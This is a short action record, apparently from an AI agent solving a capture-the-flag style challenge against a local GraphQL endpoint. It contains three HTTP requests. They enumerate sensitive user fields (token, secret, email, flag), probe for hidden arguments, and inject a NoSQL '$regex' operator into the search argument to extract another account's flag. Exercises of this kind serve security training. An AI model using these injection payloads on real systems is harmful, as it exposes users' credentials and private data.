# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"probe_user_fields","params":{"body":"{\"query\": \"query { users(search: \\\"{}\\\", options: \\\"{}\\\") { username email domains token secret id name domain flag } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"枚举 UserType 可用字段","tool_name":"do_http_request"},{"identifier":"probe_users_args","params":{"body":"{\"query\": \"query { users(search: \\\"{}\\\", options: \\\"{}\\\", filter: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"探测 users 字段其他参数","tool_name":"do_http_request"},{"identifier":"query_admin2_domain","params":{"body":"{\"query\": \"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"goodyoutriedsomethingelse\\\\\\\"}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 50}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"聚焦第二个域的 admin2 及其 flag","tool_name":"do_http_request"}],"identifier":"schema_field_enumeration"}
```

